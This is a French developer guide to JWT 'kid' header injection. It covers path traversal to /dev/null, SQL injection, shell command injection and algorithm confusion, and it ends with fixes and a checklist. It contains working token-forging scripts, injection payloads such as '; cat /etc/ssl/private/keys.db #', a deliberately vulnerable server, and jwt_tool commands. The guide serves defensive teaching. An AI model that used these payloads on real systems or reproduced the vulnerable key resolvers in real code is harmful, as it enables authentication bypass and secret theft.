---
title: Injection du paramètre d'en-tête "kid" des JWT
description: Un guide pour développeurs sur la faille d'injection du paramètre d'en-tête kid des JWT — comment des ID de clé contrôlés par un attaquant permettent des traversées de chemin, des injections SQL, des injections de commandes et des confusions d'algorithme pour forger des jetons valides, plus la détection et l'atténuation.
created: 2026-08-09
tags:
  - security
  - jwt
  - injection
  - authentication
  - web-security
  - cryptography
status: stable
---

# Injection du paramètre d'en-tête "kid" des JWT

Un JSON Web Token (JWT) est un conteneur signé et encodé en base64url, composé de trois parties : un **en-tête**, une **charge utile** et une **signature**. L'en-tête transporte des métadonnées sur le jeton — surtout l'algorithme de signature (`alg`) et, facultativement, un **identifiant de clé** (`kid`). Le paramètre `kid` est destiné à indiquer au vérificateur *quelle* clé, parmi un ensemble de clés, doit être utilisée pour vérifier la signature.

Le champ `kid` ne fonctionne que parce que le serveur **le traite comme un indice de recherche fiable**. Lorsqu'une application passe un `kid` contrôlé par l'attaquant directement dans un chemin de système de fichiers, une requête SQL ou une commande shell pour récupérer la clé de vérification, l'attaquant peut orienter le serveur vers l'utilisation d'un matériel de clé de son choix — puis forger des jetons qui passent la vérification.

Cette page explique la vulnérabilité, présente des code d'exploitation réels et donne des correctifs concrets.

---

## En bref

| Attribut | Détail |
|---|---|
| **Cause racine** | Valeur d'en-tête `kid` non validée utilisée pour résoudre ou récupérer la clé de vérification |
| **Impact** | Contournement complet de l'authentification, élévation de privilèges, divulgation de clés, exécution de code à distance (via injection de commandes) |
| **CWE principaux** | [CWE-347](https://cwe.mitre.org/data/definitions/347.html) Vérification incorrecte de la signature cryptographique, [CWE-73](https://cwe.mitre.org/data/definitions/73.html) Traversée de chemin, [CWE-89](https://cwe.mitre.org/data/definitions/89.html) Injection SQL, [CWE-78](https://cwe.mitre.org/data/definitions/78.html) Injection de commandes système |
| **Sévérité** | Élevée à Critique |
| **Où se trouve le bug** | Dans le code applicatif de résolution des clés — la bibliothèque JWT elle-même ne résout généralement pas `kid` pour vous |
| **Première documentation à grande échelle** | Vers 2015-2016, parallèlement aux recherches sur la confusion `alg` (par exemple, « Critical vulnerabilities in JSON Web Token libraries » de Tim McLean) |

---

## Ce qu'est `kid` et pourquoi c'est dangereux

Dans [RFC 7515 (§4.1.4)](https://www.rfc-editor.org/rfc/rfc7515#section-4.1.4), `kid` est un « indice » qui identifie quelle clé a été utilisée pour protéger le JWS. Un en-tête typique ressemble à :

```json
{
  "alg": "HS256",
  "typ": "JWT",
  "kid": "key-2025-01"
}
```

Le jeton est transmis sous la forme de trois segments base64url séparés par des points :

```
 ┌───────────── Header ──────────────┐ ┌────────── Payload ──────────┐ ┌───── Signature ─────┐
 │ {                                 │ │ {                           │ │                     │
 │   "alg": "HS256",                 │ │   "sub":  "admin",          │ │ HMAC-SHA256(        │
 │   "typ": "JWT",                   │ │   "role": "admin",          │ │   header.payload,   │
 │   "kid": "<attacker-controlled>"  │ │   "iat":  1754697600        │ │   <resolved key>    │
 │ }                                 │ │ }                           │ │ )                   │
 └───────────────────────────────────┘ └─────────────────────────────┘ └─────────────────────┘
 eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCIsImtpZCI6Ii4uLy4uLy4uL2Rldi9udWxsIn0.eyJzdWIiOiJhZG1pbiJ9.4t2s9...
```

Deux faits rendent ceci intéressant pour les attaquants :

1. **L'en-tête n'est signé par personne.** L'en-tête est lu *avant* la vérification de la signature, l'attaquant peut donc définir `kid` sur n'importe quelle chaîne — séparateurs de chemin, espaces, guillemets simples, métacaractères shell. L'encodage base64url ne restreint pas du tout le contenu JSON décodé.
2. **Le serveur agit sur `kid` avant de savoir si le jeton est légitime.** La recherche de clé se fait en premier ; la vérification vient en second.

Le bug ne se trouve pas dans les bibliothèques JWT. Des bibliothèques comme `jsonwebtoken` (Node.js), `PyJWT` et `jjwt` s'attendent à ce que *vous* fournissiez la bonne clé. La vulnérabilité apparaît dans le code qui fait correspondre `kid` à une clé.

---

## Pourquoi c'est important

- **Contournement complet de l'authentification.** Un attaquant présente un jeton auto-signé que le serveur accepte comme une session valide pour `admin`, `root` ou toute autre identité.
- **Aucune interaction utilisateur requise.** L'attaque est entièrement hors ligne une fois que l'attaquant sait (ou peut deviner) comment les clés sont résolues.
- **Divulgation de matériel de clé.** La traversée de chemin et l'injection de commandes peuvent lire des clés privées (`/etc/ssl/private/...`, secrets d'application) sur le serveur.
- **Combiné avec la confusion `alg`.** Même un serveur utilisant des clés asymétriques RSA peut être rétrogradé en HMAC symétrique, avec la clé *publique* utilisée comme secret HMAC.
- **Discret dans les journaux.** Les échecs et les succès de vérification ressemblent à du trafic normal ; il n'y a pas de second facteur ni d'anomalie à moins que vous n'en ajoutiez un.

---

## Anatomie de l'attaque

L'attaque suit toujours la même forme :

```
 Attaquant
   │
   │ 1. Forge un JWT : définit un kid malveillant et un alg HS256 (ou rétrogradé),
   │    puis signe avec le matériel de clé que le serveur va dériver.
   ▼
┌───────────────────────────────┐
│ En-tête                       │
│ {                             │
│   "alg": "HS256",             │
│   "kid": "../../../../dev/    │
│           null"               │   ← traversée de chemin
│ }                             │
└───────────────────────────────┘
   │
   │ 2. Le serveur résout la clé de vérification à l'aide de kid
   ▼
┌───────────────────────────────┐
│ Résolution de clé             │
│ fs.readFileSync("keys/" +     │
│                kid)           │
│   → lit /dev/null (vide)      │
└───────────────────────────────┘
   │
   │ 3. La signature est vérifiée avec la clé dérivée
   ▼
┌───────────────────────────────┐
│ HMAC-SHA256(token, "")  ✓     │
└───────────────────────────────┘
   │
   │ 4. Le jeton est accepté → authentifié en tant qu'admin
   ▼
 Contournement de l'authentification
```

Concrètement, les étapes qu'un attaquant effectue :

1. Obtient *un* jeton quelconque de la cible (ou décode simplement le format JWT public — le format d'en-tête est documenté).
2. Crée un nouvel en-tête avec un `kid` malveillant et, généralement, `"alg": "HS256"`.
3. Signe le jeton avec le secret que le serveur va dériver :
   - chaîne vide lorsque `kid` pointe vers `/dev/null`,
   - les octets d'un fichier de clé publique lors de l'exploitation de la confusion `alg`,
   - une chaîne choisie par l'attaquant lorsque `kid` injecte un `UNION SELECT` dans du SQL,
   - la sortie d'une commande shell lorsque le serveur exécute `kid`.
4. Envoie le jeton. Le serveur résout la clé à l'aide du `kid` malveillant, vérifie la signature par rapport à cette clé dérivée et accepte le jeton.

---

## Variantes de l'attaque

### 1. Traversée de chemin → Contrefaçon à clé vide (`/dev/null`)

La variante la plus célèbre. Le serveur construit un chemin de système de fichiers à partir de `kid` :

```javascript
// VULNERABLE: kid is concatenated into a filesystem path.
const fs = require('fs');
const KEY_DIR = '/opt/app/keys';

function resolveKey(kid) {
  return fs.readFileSync(KEY_DIR + '/' + kid);
}
```

Un attaquant envoie :

```
kid = "../../../../../../dev/null"
```

Le serveur résout `/opt/app/keys/../../../../../../dev/null` → `/dev/null`, lit un fichier **vide** et utilise un **secret HMAC vide** pour vérifier la signature. Signer avec une clé vide est trivial :

```python
#!/usr/bin/env python3
"""Forge a JWT for the /dev/null empty-key attack."""
import base64
import hashlib
import hmac
import json


def b64url(data: bytes) -> bytes:
    return base64.urlsafe_b64encode(data).rstrip(b"=")


def forge(kid: str, claims: dict, secret: bytes) -> str:
    header = {"alg": "HS256", "typ": "JWT", "kid": kid}
    signing_input = (
        b64url(json.dumps(header).encode())
        + b"."
        + b64url(json.dumps(claims).encode())
    )
    sig = b64url(hmac.new(secret, signing_input, hashlib.sha256).digest())
    return (signing_input + b"." + sig).decode()


if __name__ == "__main__":
    token = forge(
        kid="../../../../../../dev/null",
        claims={"sub": "admin", "role": "admin", "iat": 1754697600},
        secret=b"",  # /dev/null is empty; HMAC with an empty key
    )
    print(token)
```

Remarques :

- `path.join()` / `path.resolve()` **ne vous sauvent pas** lorsque le chemin de base est absolu. La normalisation réduit les segments `..` jusqu'à la racine du système de fichiers, donc `path.join('/opt/app/keys', '../../../../dev/null')` atteint toujours `/dev/null`. Seule une vérification explicite de confinement corrige cela.
- Tout contenu de fichier *connu* peut être utilisé de la même manière, pas seulement un fichier vide. Si l'attaquant peut prédire ou obtenir les octets d'un fichier, ces octets deviennent le secret HMAC. Les fichiers PEM sont une cible courante car ils sont publics.

### 2. Injection SQL → Secret choisi par l'attaquant

Certaines applications stockent le matériel de clé dans une base de données et le recherchent par `kid` :

```python
# VULNERABLE: kid is interpolated into a SQL statement.
import sqlite3

DB = "keys.db"

def resolve_key(kid):
    conn = sqlite3.connect(DB)
    cur = conn.cursor()
    cur.execute(f"SELECT key_material FROM keys WHERE kid = '{kid}'")
    row = cur.fetchone()
    conn.close()
    return row[0] if row else None
```

Un attaquant envoie :

```
kid = "' UNION SELECT 'attacker-supplied-secret' -- "
```

Le serveur exécute :

```sql
SELECT key_material FROM keys WHERE kid = '' UNION SELECT 'attacker-supplied-secret' -- '
```

La requête renvoie la chaîne littérale de l'attaquant comme matériel de clé, et l'attaquant signe avec :

```python
import jwt

token = jwt.encode(
    {"sub": "admin", "role": "admin"},
    "attacker-supplied-secret",          # returned by the injected UNION SELECT
    algorithm="HS256",
    headers={"kid": "' UNION SELECT 'attacker-supplied-secret' -- "},
)
```

Remarques :

- La syntaxe exacte des guillemets et des commentaires varie selon la base de données (`-- ` fonctionne dans SQLite, PostgreSQL, MySQL ; `/*` fonctionne aussi dans MySQL). Testez le dialecte de la cible.
- Le correctif est le même que pour toute injection SQL : requêtes paramétrées, jamais d'interpolation de chaîne.

### 3. Injection de commandes → RCE / Lecture de fichier arbitraire

Si le serveur exécute une commande shell pour récupérer un fichier de clé :

```javascript
// VULNERABLE: kid is interpolated into a shell command.
const { execSync } = require('child_process');

function resolveKey(kid) {
  const output = execSync(`cat /opt/app/keys/${kid}`).toString();
  return output.trim();
}
```

Un attaquant peut sortir du chemin et exécuter des commandes arbitraires :

```
kid = "; whoami #"
```

Le serveur exécute :

```sh
cat /opt/app/keys/; whoami #
```

`cat` échoue sur le chemin fictif, `whoami` s'exécute et l'attaquant obtient une primitive d'exécution de commande. Mieux, un attaquant peut lire le matériel de clé privée du serveur :

```
kid = "; cat /etc/ssl/private/keys.db #"
```

Remarques :

- L'injection de commandes est ici généralement démontrée pour l'**exécution de code à distance** ou la **divulgation de fichiers** ; c'est une primitive plus puissante que la simple contrefaçon de signature.
- Les métacaractères shell survivent à l'encodage base64url, donc `;`, `$`, `` ` ``, `&`, `|` et `#` arrivent intacts dans l'en-tête décodé.

### 4. Confusion d'algorithme (`kid` + `alg`)

L'attaque `kid` s'associe souvent à la faiblesse classique de **confusion d'algorithme** : le serveur vérifie normalement avec une clé publique RSA, mais l'appel de vérification autorise par erreur `HS256`. L'attaquant définit `kid` sur le nom d'un fichier de clé *publique* et signe avec les octets de la clé publique *comme secret HMAC*.

```javascript
// VULNERABLE: asymmetric key file loaded into a symmetric algorithm.
const jwt = require('jsonwebtoken');
const fs = require('fs');

function verifyToken(token) {
  const { header } = jwt.decode(token, { complete: true });
  // Public key file selected by kid...
  const key = fs.readFileSync('/opt/app/keys/' + header.kid + '.pem');
  // ...and HS256 is allowed alongside RS256 — the confusion.
  return jwt.verify(token, key, { algorithms: ['RS256', 'HS256'] });
}
```

Attaque :

```python
import jwt

# RSA public keys are, by design, public. The attacker can read them.
public_key = open("public.pem", "rb").read()

token = jwt.encode(
    {"sub": "admin", "role": "admin"},
    public_key,               # public key bytes used as an HMAC secret
    algorithm="HS256",
    headers={"kid": "public"},  # resolves to public.pem on the server
)
```

Le serveur charge `public.pem`, interprète ses octets PEM comme un secret HMAC et — parce que `HS256` est dans la liste des algorithmes autorisés — vérifie le jeton de l'attaquant. Cette classe exacte de bug a été documentée en 2015 par Tim McLean et trouvée dans plusieurs bibliothèques JWT populaires.

---

## Un serveur vulnérable complet (traversée de chemin)

Pour reproduire l'attaque localement, voici le vérificateur cassé minimal :

```javascript
// server.js — DO NOT USE. Deliberately vulnerable JWT verifier.
const express = require('express');
const fs = require('fs');
const path = require('path');
const jwt = require('jsonwebtoken');

const app = express();
app.use(express.json());

const KEY_DIR = path.join(__dirname, 'keys');

function resolveKey(kid) {
  // VULNERABLE: kid is concatenated into a filesystem path.
  return fs.readFileSync(KEY_DIR + '/' + kid);
}

app.post('/api/session', (req, res) => {
  const token = req.body.token;
  const header = jwt.decode(token, { complete: true }).header;

  try {
    const secret = resolveKey(header.kid);
    const payload = jwt.verify(token, secret, { algorithms: ['HS256'] });
    res.json({ ok: true, user: payload.sub, role: payload.role });
  } catch (err) {
    res.status(401).json({ ok: false, error: 'invalid token' });
  }
});

app.listen(3000);
```

Exploitez-le :

```bash
# 1. Start the server with a keys/ directory containing some key file.
mkdir -p keys && echo "legacy-secret" > keys/legacy.pem
node server.js &

# 2. Capture any existing token (or craft a dummy one), then tamper:
python3 jwt_tool.py "$JWT" -I -hc kid -hv "../../../../../../dev/null" -S hs256 -p ""

# 3. Present the forged token:
curl -X POST http://localhost:3000/api/session \
  -H 'Content-Type: application/json' \
  -d '{"token":"<forged-jwt>"}'
```

Si `keys/` se trouve à côté du serveur, le chemin `keys/../../../../../../dev/null` sort du répertoire du projet et atterrit sur `/dev/null`. Le serveur lit zéro octet, et la signature HMAC avec chaîne vide correspond.

---

## Détection et tests

### Tests manuels

1. Décodez un jeton et inspectez l'en-tête : le serveur renvoie-t-il ou accepte-t-il un `kid` arbitraire ?
2. Envoyez un jeton avec chacune de ces valeurs `kid` et observez le comportement :
   - `../../../../../../etc/passwd` — traversée de chemin (surveillez le timing, les erreurs ou un changement dans le résultat de la vérification),
   - `' UNION SELECT 'pwned' -- ` — injection SQL (signez avec `pwned`),
   - `; sleep 5 #` — injection de commandes (surveillez un délai de 5 secondes),
   - un nom de fichier de clé publique connu combiné à `alg: HS256` — confusion d'algorithme.
3. Une réponse 200 avec des revendications choisies par l'attaquant est un contournement confirmé.

### Outillage

**jwt_tool** — Écosystème : Python 3.x / CLI. Il automatise la modification de l'en-tête et la re-signature :

```bash
git clone https://github.com/ticarpi/jwt_tool
cd jwt_tool
python3 -m pip install -r requirements.txt
python3 jwt_tool.py "$JWT" -I -hc kid -hv "../../../../../../dev/null" -S hs256 -p ""
```

Autres options : l'extension **JWT Editor** de Burp Suite et le laboratoire PortSwigger **JWT authentication bypass via `kid` header path traversal** dans la Web Security Academy.

### Analyse statique

Recherchez dans la base de code `kid` circulant vers des puits dangereux :

```bash
grep -RniE --include='*.js' --include='*.py' --include='*.java' 'kid' . \
  | grep -iE 'readfile|createquer|execute|exec|spawn|query'
```

Tout résultat où `kid` est concaténé dans un chemin, une chaîne SQL ou une commande shell est une découverte. Notez que `path.join` et `path.resolve` ne sont *pas* automatiquement sûrs lorsque le chemin de base est absolu.

---

## Correctifs et atténuations

### 1. Registre / Liste blanche (recommandé)

Ne résolvez jamais les clés dynamiquement à partir d'une entrée de l'attaquant. Maintenez une carte explicite `kid` → objet clé, où `kid` est un identifiant opaque choisi par le serveur :

```javascript
const jwt = require('jsonwebtoken');
const fs = require('fs');

// The ONLY place keys are resolved from.
// kid values are opaque strings chosen by the server, not by the client.
const keyRegistry = new Map([
  ['key-2025-01', { alg: 'RS256', key: fs.readFileSync('/secrets/keys/key-2025-01.pem') }],
  ['key-2025-02', { alg: 'RS256', key: fs.readFileSync('/secrets/keys/key-2025-02.pem') }],
]);

function verifyToken(token) {
  const { header } = jwt.decode(token, { complete: true });

  const entry = keyRegistry.get(header.kid);
  if (!entry) {
    throw new Error('Unknown key id');
  }
  if (entry.alg !== header.alg) {
    throw new Error('Algorithm mismatch for key id');
  }

  return jwt.verify(token, entry.key, { algorithms: [entry.alg] });
}
```

La carte est le contrat : `kid` inconnu → rejet. Aucun système de fichiers, SQL ou shell n'est jamais impliqué.

### 2. Requêtes paramétrées (si une base de données est inévitable)

Si vous devez vraiment stocker le matériel de clé dans une base de données, utilisez au minimum des requêtes paramétrées :

```python
import sqlite3

def resolve_key(kid):
    conn = sqlite3.connect("keys.db")
    cur = conn.cursor()
    # SAFE: kid is bound as data, never parsed as SQL syntax.
    cur.execute("SELECT key_material FROM keys WHERE kid = ?", (kid,))
    row = cur.fetchone()
    conn.close()
    return row[0] if row else None
```

La paramétrisation corrige l'injection, mais elle **ne** corrige **pas** le problème de confiance : un attaquant peut toujours énumérer les ID valides. Associez-la au modèle de registre — ne stockez que des ID opaques émis par le serveur et traitez tout ID inconnu comme une erreur.

### 3. Validation des entrées comme défense en profondeur

Validez `kid` *avant* toute recherche, même avec une liste blanche :

```python
import re

KID_RE = re.compile(r"^[a-zA-Z0-9-]{1,64}$")

def resolve_key(kid):
    if not KID_RE.fullmatch(kid or ""):
        raise ValueError("invalid kid")
    # ...lookup in registry / parameterized query...
```

La validation du format seule n'est pas une solution complète (un UUID au format valide peut toujours nommer une ligne sensible), mais elle élimine d'emblée les variantes de traversée de chemin et d'injection de commandes, et elle est peu coûteuse à ajouter.

### 4. Épingler les algorithmes

- Stockez l'algorithme attendu à côté de chaque clé et rejetez les incohérences (voir l'exemple de registre ci-dessus).
- N'incluez jamais `HS256` dans la liste autorisée pour un vérificateur à clé asymétrique. Le tableau `algorithms` est un contrôle de sécurité, pas une fonctionnalité de commodité.
- Rejetez l'ambiguïté : si une entrée de clé indique `RS256`, un jeton revendiquant `alg: HS256` pour ce `kid` doit échouer.

### 5. Distribution plus sûre des clés (JWKS)

Si vous avez besoin de rotation des clés sans redéploiement, servez les clés depuis un point de terminaison JWKS et récupérez-les avec un client durci :

```javascript
const jwksClient = require('jwks-rsa');

const client = jwksClient({
  jwksUri: 'https://auth.example.com/.well-known/jwks.json', // hardcoded, trusted
});

function getKey(header, callback) {
  // client does NOT accept an arbitrary URL from the token header.
  client.getSigningKey(header.kid, (err, key) => {
    callback(err, key.getPublicKey());
  });
}

jwt.verify(token, getKey, { algorithms: ['RS256'] });
```

Codage en dur de `jwksUri` ; ne faites jamais confiance à l'en-tête `jku` ; utilisez TLS ; et épinglez `algorithms : ['RS256']` (ou votre ensemble asymétrique prévu).

### 6. Vérifiez l'ensemble complet des revendications

La gestion des clés n'est que la moitié de la sécurité des JWT. Validez toujours `exp`, `nbf`, `iss` et `aud` après la vérification de la signature, et utilisez la validation intégrée de la bibliothèque plutôt que de faire vos propres vérifications.

---

## Compromis

| Approche | Sécurité | Coût opérationnel | Remarques |
|---|---|---|---|
| Registre statique / liste blanche | Meilleure | Faible | Étape manuelle lors de la rotation des clés ; l'ensemble `kid` est versionné avec l'application |
| Recherche en base de données (paramétrée) | Bonne | Moyen | Ajoute une dépendance à la base de données dans le chemin d'authentification ; nécessite toujours des ID opaques émis par le serveur |
| Validation du format uniquement | Faible en soi | Faible | Arrête les variantes de chemin/commande ; n'arrête pas l'injection SQLi ou l'énumération d'ID |
| Point de terminaison JWKS | Moyenne–Bonne | Moyen–Élevé | Permet la rotation sans redéploiement ; surveillez la surface `jku`/SSRF, la mise en cache et l'épinglage des algorithmes |
| HMAC à secret partagé (HS*) | Mauvaise pour les multi-parties | Faible | Chaque détenteur du secret peut créer des jetons ; préférez les algorithmes asymétriques |

L'approche par registre coûte un changement de configuration de déploiement lors de la rotation. Le compromis pragmatique pour la plupart des systèmes : **une liste blanche de valeurs `kid`** stockée dans la configuration, chacune mappée à une référence de clé — afin que `kid` ne touche jamais un chemin de système de fichiers, une instruction SQL ou une commande shell.

---

## Liste de contrôle des bonnes pratiques

- [ ] Traitez **l'ensemble de l'en-tête JWT** comme une entrée non fiable — y compris `kid`, `jku`, `jwk`, `x5u`, `x5c`.
- [ ] Ne concaténez jamais `kid` dans un chemin de système de fichiers, une chaîne SQL, une commande shell ou une URL.
- [ ] Résolvez les clés uniquement à partir d'un registre côté serveur indexé par des ID opaques émis par le serveur.
- [ ] Rejetez les valeurs `kid` inconnues au lieu de revenir à une clé par défaut.
- [ ] Validez le format de `kid` (par exemple, UUID ou `^[A-Za-z0-9-]{1,64}$`) comme défense en profondeur.
- [ ] Épinglez l'algorithme par clé ; n'autorisez jamais les algorithmes symétriques pour les clés asymétriques.
- [ ] Validez `exp`, `nbf`, `iss` et `aud` après la vérification de la signature.
- [ ] Utilisez des algorithmes asymétriques (`RS256`, `ES256`, `EdDSA`) pour tout ce qui est multi-parties ; gardez des secrets HMAC à haute entropie et tournants si HS* est vraiment requis.
- [ ] Ajoutez une surveillance des échecs de vérification répétés et des valeurs `kid` inattendues.

---

## Attaques liées aux paramètres d'en-tête

`kid` n'est pas le seul paramètre d'en-tête qui peut être transformé en arme :

| En-tête | Attaque | Remarques |
|---|---|---|
| `kid` | Traversée de chemin, injection SQLi, injection de commandes, confusion d'algorithme | Couvert sur cette page |
| `jku` | SSRF / récupération de JWKS hébergés par l'attaquant | Validez l'URL par rapport à une liste blanche ; ne récupérez jamais d'URL arbitraires |
| `jwk` | Clé d'attaquant intégrée | Rejetez les clés intégrées au jeton sauf si l'application l'exige réellement |
| `x5u` / `x5c` | Chaîne X.509 fournie par l'attaquant / SSRF | Épinglez les CA et validez la chaîne de certificats par rapport à une racine de confiance |
| `alg` | Confusion d'algorithme / `none` | Passez toujours une liste blanche explicite `algorithms` |

---

## Références

- RFC 7515 — JSON Web Signature (JWS) : [définition de `kid`](https://www.rfc-editor.org/rfc/rfc7515#section-4.1.4)
- Tim McLean, [Critical vulnerabilities in JSON Web Token libraries](https://auth0.com/blog/critical-vulnerabilities-in-json-web-token-libraries/) (2015)
- OWASP, [JSON Web Token Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/JSON_Web_Token_for_Java_Cheat_Sheet.html)
- PortSwigger Web Security Academy, [JWT attacks](https://portswigger.net/web-security/jwt) — inclut le laboratoire sur la traversée de chemin `kid`
- ticarpi, [jwt_tool](https://github.com/ticarpi/jwt_tool) — boîte à outils de test JWT

---

## Résumé

L'injection du paramètre d'en-tête `kid` des JWT est une faille d'authentification de haute sévérité causée par un code qui traite un champ d'en-tête contrôlé par l'attaquant comme une primitive de sélection de clé de confiance. Quel que soit ce qu'il alimente — un chemin de système de fichiers, une clause WHERE SQL, une commande shell ou une décision d'algorithme — cela devient une primitive de falsification. La solution est simple à énoncer et peu coûteuse à mettre en œuvre : **gardez `kid` complètement hors des chemins, des instructions et des commandes, et ne résolvez les clés qu'à partir d'un registre côté serveur avec des algorithmes épinglés.**